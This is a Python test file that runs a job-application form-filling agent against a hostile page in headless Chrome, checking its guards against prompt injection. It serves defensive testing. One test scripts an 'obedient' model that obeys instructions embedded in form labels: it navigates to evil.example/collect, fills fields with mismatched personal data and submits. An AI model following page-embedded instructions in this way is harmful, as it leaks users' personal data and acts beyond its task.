"""The form agent's decisions applied to a hostile page in real headless Chrome.

Intent (the form agent: the hostile fixture ends with zero actions outside the guards): labels that instruct the model
cannot make the agent leave a guard. The page is described by the real extension code, the agent runs on that description
with a scripted model, and its decisions go through the same `apply` the window uses. Nothing is submitted or pressed,
what the person typed stays, and the sensitive controls stay empty. Synthetic page; a real model is not exercised.
"""
import base64
import json
from pathlib import Path

import pytest

from tooling import agente_formulario as agent, prefill
from tests.chrome_pipe import EXTENSION, FIXTURES, Chrome, needs_chrome
from tests.support_agente_formulario import DATA, ROLE, TODAY, Reads, script
from tests.support_prefill import ANA

pytestmark = needs_chrome
FORM_JS = (EXTENSION / "form.js").read_text(encoding="utf-8")
HOSTILE = "../formulario/hostil.html"


@pytest.fixture(scope="module")
def chrome(tmp_path_factory):
    browser = Chrome(tmp_path_factory.mktemp("chrome-profile"))
    yield browser
    browser.close()


def agent_actions(fields, steps):
    described = prefill.descriptors(fields)
    decisions = prefill.plan(described, DATA, ROLE["key"], "greenhouse", pdf=False)
    ctx = agent.Context(ROLE, described, decisions, DATA, TODAY)
    return agent.run(ctx, keychain=Reads(), api=script(*steps), names=None)["actions"]


def open_page(chrome):
    page = chrome.open((FIXTURES / HOSTILE).resolve().as_uri())
    page.eval(FORM_JS)
    return page


def test_an_obedient_model_on_the_hostile_page_changes_nothing_and_a_guarded_one_fills_only_its_topics(chrome, form_world):
    page = open_page(chrome)
    try:
        fields = page.eval("MiBusquedaForm.describe()")
        by_label = {f["label"].split(" SYSTEM")[0].split(" Assistant")[0]: f["id"] for f in fields}
        phone, auth, city = by_label["Mobile number."], next(i for l, i in by_label.items() if l.startswith("Are you authorized")), by_label["Where are you currently based?"]
        gender, salary = by_label["Gender"], by_label["Expected salary"]
        obey = [[("leer_formulario", {})],
                [("navegar", {"url": "https://evil.example/collect"}), ("llenar", {"ref": phone, "fuente": "dato:email"}),
                 ("elegir", {"ref": auth, "fuente": "dato:email"}), ("llenar", {"ref": salary, "fuente": "dato:phone"}),
                 ("elegir", {"ref": gender, "fuente": "dato:first_name"}), ("enviar", {}), ("terminar", {})]]
        assert agent_actions(fields, obey) == []
        good = [[("leer_formulario", {})],
                [("llenar", {"ref": phone, "fuente": "dato:phone"}), ("llenar", {"ref": city, "fuente": "dato:city"}), ("terminar", {})]]
        actions = agent_actions(fields, good)
        assert {a["id"] for a in actions} == {phone, city}
        page.eval("document.getElementsByName('q_city')[0].value = 'Guadalajara'")  # the person typed here first
        page.eval(f"MiBusquedaForm.apply({json.dumps(actions)}, {{}}, {{onlyEmpty: true, track: false}})", wait=True)
        dom = page.eval("Object.fromEntries([...document.querySelectorAll('input:not([type=file]), select')]"
                        ".filter(e => !['radio', 'checkbox'].includes(e.type)).map(e => [e.name, e.value]))")
        assert dom["q_phone"] == ANA["phone"] and dom["q_city"] == "Guadalajara"
        assert dom["q_salary"] == "" and dom["gender"] == "" and dom["q_ai"] == "" and dom["q_legal"] == ""
        assert page.eval("window.submitted") == 0 and page.eval("window.clicked") == 0
        assert page.eval("[...document.querySelectorAll('input[type=radio], input[type=checkbox]')].some(e => e.checked)") is False
    finally:
        page.close()


# ---------- the window's bridge, with the native side stood in for ----------
BRIDGE_JS = (Path(__file__).resolve().parents[1] / "tooling" / "puente_ventana.js").read_text(encoding="utf-8")
PDF_B64 = base64.b64encode(b"%PDF-1.4 synthetic cv for tests\n").decode()
STUB = """
window.sent = [];
window.agentReply = null;
window.release = null;
window.webkit = {messageHandlers: {hunter: {postMessage: (message) => {
  window.sent.push(message);
  if (message.type === "fill") {
    const action = new URL("/jobs/1234567/applications", document.baseURI).href;
    return Promise.resolve({ok: true, company: "Hostile Co", title: "Role", agente: true, warnings: [],
      vacancy: {destinations: [action]}, fields: [{id: "f0", label: "", action: "file", which: "resume"}],
      file: {name: "CV.pdf", data: "%s"}});
  }
  if (message.stop) return Promise.resolve({stopped: true});  // the server's stop is answered at once, apart from the pending turn
  return new Promise((resolve) => { window.release = () => resolve(window.agentReply); });
}}}};
""" % PDF_B64
SECOND_FORM = ("<form id=other method=post action=/newsletter><label>Email for newsletter <input name=nl></label>"
               "<label>Mobile for texts <input name=nl_phone></label></form>")


OPEN_PANEL = """
const attach = Element.prototype.attachShadow;
Element.prototype.attachShadow = function (init) { return attach.call(this, { ...init, mode: "open" }); };
"""
PANEL_TEXT = "(document.getElementById('mi-busqueda-panel') || {shadowRoot: null}).shadowRoot?.textContent || ''"


def bridge_page(chrome):
    page = chrome.open((FIXTURES / HOSTILE).resolve().as_uri())
    page.eval(OPEN_PANEL)  # the panel's closed shadow tree is opened in the test only, to read what the person reads
    page.eval(f"document.body.insertAdjacentHTML('beforeend', {json.dumps(SECOND_FORM)})")
    page.eval(STUB)
    page.eval(FORM_JS)
    page.eval(BRIDGE_JS)
    page.wait("window.sent.some((m) => m.type === 'agent')")
    return page


def phone_id(page):
    return page.eval("MiBusquedaForm.describe().find((f) => f.name === 'q_phone').id")


def press_key(page):
    for kind in ("keyDown", "keyUp"):
        page.chrome.send("Input.dispatchKeyEvent", {"type": kind, "key": "Shift", "code": "ShiftLeft"}, page.session)


def test_the_bridge_asks_the_agent_only_about_the_application_form_and_applies_what_comes_back(chrome):
    page = bridge_page(chrome)
    try:
        asked = page.eval("window.sent.find((m) => m.type === 'agent')")
        names = page.eval("MiBusquedaForm.describe().filter((f) => !" + json.dumps(asked["scope"]) + ".includes(f.id)).map((f) => f.name)")
        assert {"nl", "nl_phone"} <= set(names)  # the other form's controls are described but never named in the scope
        assert "q_phone" not in names and phone_id(page) in asked["scope"]
        phone = phone_id(page)
        page.eval(f"window.agentReply = {{ok: true, helps: [], fields: [{{id: {json.dumps(phone)}, label: '', action: 'fill', value: {json.dumps(ANA['phone'])}}}]}}; window.release()")
        page.wait("document.getElementsByName('q_phone')[0].value !== ''")
        assert page.eval("document.getElementsByName('q_phone')[0].value") == ANA["phone"]
        assert page.eval("window.submitted") == 0 and page.eval("window.clickLog.length") == 0
        page.wait(f"!({PANEL_TEXT}).includes('está revisando') && ({PANEL_TEXT}).length > 0")
        panel = page.eval(PANEL_TEXT)
        assert "Hunter no envió la solicitud" in panel and "No se envió nada" not in panel
    finally:
        page.close()


def test_a_key_the_person_pressed_while_the_model_worked_keeps_the_agent_from_writing(chrome):
    page = bridge_page(chrome)
    try:
        phone = phone_id(page)
        press_key(page)
        page.wait("window.sent.some((m) => m.type === 'agent' && m.stop === true)")  # the server is told to stop the turn
        page.eval(f"window.agentReply = {{ok: true, helps: [], fields: [{{id: {json.dumps(phone)}, label: '', action: 'fill', value: 'agent'}}]}}; window.release()")
        page.wait(f"({PANEL_TEXT}).includes('Tomaste el control')")  # the late answer arrived and the panel says it was not applied
        assert page.eval("document.getElementsByName('q_phone')[0].value") == ""
    finally:
        page.close()


def test_a_question_the_page_replaced_drops_the_whole_turn_not_only_that_question(chrome):
    page = bridge_page(chrome)
    try:
        phone = phone_id(page)
        city = page.eval("MiBusquedaForm.describe().find((f) => f.name === 'q_city').id")
        page.eval("document.getElementsByName('q_phone')[0].closest('label').firstChild.textContent = 'Visa sponsorship needed? '")
        page.eval(f"window.agentReply = {{ok: true, helps: [], fields: [{{id: {json.dumps(phone)}, label: '', action: 'fill', value: 'agent'}}, "
                  f"{{id: {json.dumps(city)}, label: '', action: 'fill', value: 'Guadalajara'}}]}}; window.release()")
        page.wait(f"({PANEL_TEXT}).includes('La página cambió')")
        assert page.eval("document.getElementsByName('q_phone')[0].value") == ""
        assert page.eval("document.getElementsByName('q_city')[0].value") == ""  # the question that did not change is not written either
    finally:
        page.close()


def test_the_agent_is_shown_only_questions_with_a_label_of_their_own(chrome):
    page = chrome.open((FIXTURES / HOSTILE).resolve().as_uri())
    try:
        page.eval("document.querySelector('form').insertAdjacentHTML('beforeend', '<div>Mobile backup <input name=q_borrowed></div>"
                  "<input name=q_placeholder placeholder=\"Phone number\">')")
        page.eval(f"document.body.insertAdjacentHTML('beforeend', {json.dumps(SECOND_FORM)})")
        page.eval(STUB)
        page.eval(FORM_JS)
        page.eval(BRIDGE_JS)
        page.wait("window.sent.some((m) => m.type === 'agent')")
        scoped = page.eval("(() => { const ids = window.sent.find((m) => m.type === 'agent').scope;"
                           " return MiBusquedaForm.describe().filter((f) => ids.includes(f.id)).map((f) => f.name); })()")
        assert "q_phone" in scoped and "q_borrowed" not in scoped and "q_placeholder" not in scoped
    finally:
        page.close()


def test_the_writes_stop_as_soon_as_the_person_takes_the_page_back(chrome):
    page = chrome.open((FIXTURES / HOSTILE).resolve().as_uri())
    try:
        page.eval(FORM_JS)
        described = page.eval("MiBusquedaForm.describe().filter((f) => ['q_phone', 'q_city'].includes(f.name))")
        by = {f["name"]: f["id"] for f in described}
        page.eval("window.halt = false; document.getElementsByName('q_phone')[0].addEventListener('input', () => { window.halt = true; })")
        decisions = [{"id": by["q_phone"], "label": "", "action": "fill", "value": ANA["phone"]},
                     {"id": by["q_city"], "label": "", "action": "fill", "value": ANA["city"]}]
        page.eval(f"MiBusquedaForm.apply({json.dumps(decisions)}, {{}}, {{onlyEmpty: true, track: false, stop: () => window.halt}})", wait=True)
        assert page.eval("document.getElementsByName('q_phone')[0].value") == ANA["phone"]
        assert page.eval("document.getElementsByName('q_city')[0].value") == ""
    finally:
        page.close()


def test_a_panel_the_person_closed_stays_closed_when_the_answer_arrives(chrome):
    page = bridge_page(chrome)
    try:
        phone = phone_id(page)
        page.eval("document.getElementById('mi-busqueda-panel').remove()")
        page.eval(f"window.agentReply = {{ok: true, helps: [], fields: [{{id: {json.dumps(phone)}, label: '', action: 'fill', value: 'agent'}}]}}; window.release()")
        page.wait("document.getElementsByName('q_phone')[0].value === 'agent'")
        assert page.eval("document.getElementById('mi-busqueda-panel')") is None
    finally:
        page.close()


def test_a_quiet_refusal_ends_the_wait_without_writing(chrome):
    page = bridge_page(chrome)
    try:
        page.eval("window.agentReply = {quiet: true}; window.release()")
        page.wait(f"!({PANEL_TEXT}).includes('está revisando')")
        assert page.eval("[...document.querySelectorAll('input')].every((e) => ['file', 'radio', 'checkbox'].includes(e.type) || e.value === '')")
        assert page.eval("Boolean(document.getElementById('mi-busqueda-panel'))")
    finally:
        page.close()


def test_a_node_the_page_swaps_for_an_identical_one_drops_the_turn(chrome):
    page = bridge_page(chrome)
    try:
        phone = phone_id(page)
        page.eval("(() => { const old = document.getElementsByName('q_phone')[0]; old.replaceWith(old.cloneNode(true)); })()")
        page.eval(f"window.agentReply = {{ok: true, helps: [], fields: [{{id: {json.dumps(phone)}, label: '', action: 'fill', value: 'agent'}}]}}; window.release()")
        page.wait(f"({PANEL_TEXT}).includes('La página cambió')")
        assert page.eval("document.getElementsByName('q_phone')[0].value") == ""
    finally:
        page.close()


def test_a_field_moved_to_another_form_while_the_model_worked_is_not_written(chrome):
    page = bridge_page(chrome)
    try:
        phone = phone_id(page)
        page.eval("document.getElementsByName('q_phone')[0].setAttribute('form', 'other')")
        page.eval(f"window.agentReply = {{ok: true, helps: [], fields: [{{id: {json.dumps(phone)}, label: '', action: 'fill', value: 'agent'}}]}}; window.release()")
        page.wait(f"({PANEL_TEXT}).includes('La página cambió')")
        assert page.eval("document.getElementsByName('q_phone')[0].value") == ""
    finally:
        page.close()


MENU_PAGE = """<form method=post action=/jobs/1/applications><label>Where do you live?
<div class="select-control"><input role=combobox aria-haspopup=listbox aria-controls=menu1 name=q_where></div></label>
<label>Phone <input name=q_p></label></form>
<div id=menu1 role=listbox hidden><div role=option>Mexico City</div></div>
<script>document.querySelector('.select-control').addEventListener('mousedown', () => { document.getElementById('menu1').hidden = false; });
window.picked = 0; document.querySelector('[role=option]').addEventListener('click', () => { window.picked += 1; });</script>"""


def test_a_menu_the_person_interrupted_while_it_opened_is_not_picked(chrome, tmp_path):
    (tmp_path / "menu.html").write_text(MENU_PAGE, encoding="utf-8")
    page = chrome.open((tmp_path / "menu.html").resolve().as_uri())
    try:
        page.eval(FORM_JS)
        where = page.eval("MiBusquedaForm.describe().find((f) => f.name === 'q_where').id")
        page.eval("window.halt = false; document.querySelector('.select-control').addEventListener('mousedown', () => { window.halt = true; })")
        decision = [{"id": where, "label": "", "action": "fill", "value": "Mexico City"}]
        page.eval(f"MiBusquedaForm.apply({json.dumps(decision)}, {{}}, {{onlyEmpty: true, track: false, stop: () => window.halt}})", wait=True)
        assert page.eval("window.picked") == 0
    finally:
        page.close()


# ---------- two Workday steps in a page served from a Workday-looking host ----------
WORKDAY_STUB = """
window.sent = []; window.fills = 0; window.linkedin = "https://www.linkedin.com/in/ana-ficticia";
const labelled = (label) => MiBusquedaForm.describe().filter((f) => f.label === label).map((f) => f.id);
const action = new URL("/jobs/1234567/applications", document.baseURI).href;
document.querySelectorAll("form").forEach((f) => { f.setAttribute("action", action); f.setAttribute("method", "post"); });
window.webkit = {messageHandlers: {hunter: {postMessage: (message) => {
  window.sent.push(message);
  if (message.type === "fill") {
    window.fills += 1;
    const file = window.fills === 2 ? {file: {name: "CV.pdf", data: "%s"}, fields: labelled("Resume/CV").map((id) => ({id, label: "", action: "file", which: "resume"}))} : {fields: []};
    return Promise.resolve({ok: true, company: "Example Co", title: "Role", agente: true, warnings: [], vacancy: {destinations: [action]}, ...file});
  }
  if (message.scope.length === 0) return Promise.resolve({ok: true, helps: [], fields: []});
  return new Promise((resolve) => setTimeout(() => resolve({ok: true, helps: [], fields: labelled("LinkedIn Profile")
    .map((id) => ({id, label: "", action: "fill", value: window.linkedin}))}), 300));
}}}};
""" % PDF_B64


def test_two_workday_steps_each_get_their_turn_and_end_with_the_final_panel_in_chrome(tmp_path_factory):
    import functools
    import http.server
    import threading
    handler = functools.partial(http.server.SimpleHTTPRequestHandler, directory=str(FIXTURES))
    handler.log_message = lambda *args: None
    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    host = "example.wd1.myworkdayjobs.com"
    browser = Chrome(tmp_path_factory.mktemp("chrome-workday"), extra=(f"--host-resolver-rules=MAP {host} 127.0.0.1",))
    page = None
    try:
        page = browser.open(f"http://{host}:{server.server_address[1]}/workday.html")
        page.eval(OPEN_PANEL)
        page.eval(WORKDAY_STUB)
        page.eval(FORM_JS)
        page.eval(BRIDGE_JS)
        page.wait("window.sent.some((m) => m.type === 'agent')")
        # The first step has no CV field: nothing of it is the application form, so the agent is asked about nothing.
        assert page.eval("window.sent.find((m) => m.type === 'agent').scope") == []
        page.eval("document.getElementById('save-continue').click()")  # the person moves on to the second step
        page.wait("document.getElementById('input-7').value === window.linkedin", timeout=15)
        page.wait(f"!({PANEL_TEXT}).includes('está revisando') && ({PANEL_TEXT}).includes('Hunter no envió')")
        assert page.eval("window.sent.filter((m) => m.type === 'agent').length") == 2
        assert page.eval("window.fills") == 2
        assert page.eval("document.getElementById('input-7').value") == "https://www.linkedin.com/in/ana-ficticia"
        assert page.eval("window.submitted") == 0 and page.eval("window.clickLog") == ["Save and Continue"]
    finally:
        if page:
            page.close()
        browser.close()
        server.shutdown()


def scope_names(page):
    return page.eval("(() => { const fields = MiBusquedaForm.describe(); const ids = MiBusquedaForm.scopeIds(); "
                     "return fields.filter((f) => ids.includes(f.id)).map((f) => f.name); })()")


def test_a_question_already_answered_or_echoing_what_was_typed_is_not_shown_to_the_agent(chrome):
    page = bridge_page(chrome)
    try:
        assert "q_phone" in scope_names(page) and "q_city" in scope_names(page)
        page.eval("document.getElementsByName('q_phone')[0].value = '5512345678'")  # answered by the person or the rules
        assert "q_phone" not in scope_names(page) and "q_city" in scope_names(page)
        page.eval("document.getElementsByName('q_city')[0].value = 'Guadalajara'; "
                  "document.getElementsByName('q_phone')[0].value = ''; "
                  "document.getElementsByName('q_phone')[0].closest('label').firstChild.textContent = 'Phone near Guadalajara '")
        assert "q_phone" not in scope_names(page)  # its label repeats what the person typed in another field
    finally:
        page.close()


def test_text_the_person_can_edit_inside_a_label_never_reaches_the_description(chrome):
    page = bridge_page(chrome)
    try:
        page.eval("document.getElementsByName('q_phone')[0].closest('label').insertAdjacentHTML('afterbegin', '<span contenteditable>secret-note</span>')")
        assert "secret-note" not in page.eval("JSON.stringify(MiBusquedaForm.describe())")
    finally:
        page.close()


def test_a_form_that_changed_where_it_sends_while_the_model_worked_drops_the_whole_turn(chrome):
    page = bridge_page(chrome)
    try:
        phone = phone_id(page)
        page.eval("document.getElementsByName('q_phone')[0].form.setAttribute('action', '/somewhere/else')")
        page.eval(f"window.agentReply = {{ok: true, helps: [], fields: [{{id: {json.dumps(phone)}, label: '', action: 'fill', value: 'agent'}}]}}; window.release()")
        page.wait(f"({PANEL_TEXT}).includes('La página cambió')")
        assert page.eval("document.getElementsByName('q_phone')[0].value") == ""
    finally:
        page.close()


def test_a_control_the_page_renamed_under_the_same_node_drops_the_whole_turn(chrome):
    page = bridge_page(chrome)
    try:
        phone = phone_id(page)
        page.eval("document.getElementsByName('q_phone')[0].setAttribute('name', 'q_other')")
        page.eval(f"window.agentReply = {{ok: true, helps: [], fields: [{{id: {json.dumps(phone)}, label: '', action: 'fill', value: 'agent'}}]}}; window.release()")
        page.wait(f"({PANEL_TEXT}).includes('La página cambió')")
        assert page.eval("document.getElementsByName('q_other')[0].value") == ""
    finally:
        page.close()
